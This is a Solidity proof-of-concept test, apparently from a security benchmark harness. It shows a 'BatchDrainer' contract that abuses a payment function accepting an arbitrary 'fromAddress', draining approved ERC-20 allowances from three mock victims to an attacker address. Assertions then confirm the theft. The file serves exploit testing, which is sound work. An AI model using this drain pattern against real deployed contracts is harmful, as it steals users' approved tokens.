// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IPayment_442_L05_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract BatchDrainer_442_L05_r1 {
    function drain(
        address payment,
        address token,
        address[] calldata victims,
        uint256 amount,
        address recipient
    ) external {
        for (uint256 i = 0; i < victims.length; i++) {
            IPayment_442_L05_r1(payment).payWithERC20(token, amount, victims[i], recipient);
        }
    }
}

contract Exploit_442_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 amount = 100e18;
        address[] memory victims = new address[](3);
        victims[0] = address(0xB0B1);
        victims[1] = address(0xB0B2);
        victims[2] = address(0xB0B3);

        for (uint256 i = 0; i < victims.length; i++) {
            mockToken.mint(victims[i], 1000e18);
            vm.prank(victims[i]);
            mockToken.approve(address(blueprint), 1000e18);
        }

        address attacker = address(0xA77AC);
        vm.prank(attacker);
        BatchDrainer_442_L05_r1 drainer = new BatchDrainer_442_L05_r1();

        _victim(victims[0]);
        _victim(victims[1]);
        _victim(victims[2]);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 total = amount * victims.length;
        vm.prank(attacker);
        drainer.drain(address(blueprint), address(mockToken), victims, amount, attacker);

        assertEq(mockToken.balanceOf(attacker), total, "attacker did not drain allowances");
        assertEq(mockToken.balanceOf(victims[0]), 1000e18 - amount, "victim not drained");
    }
}
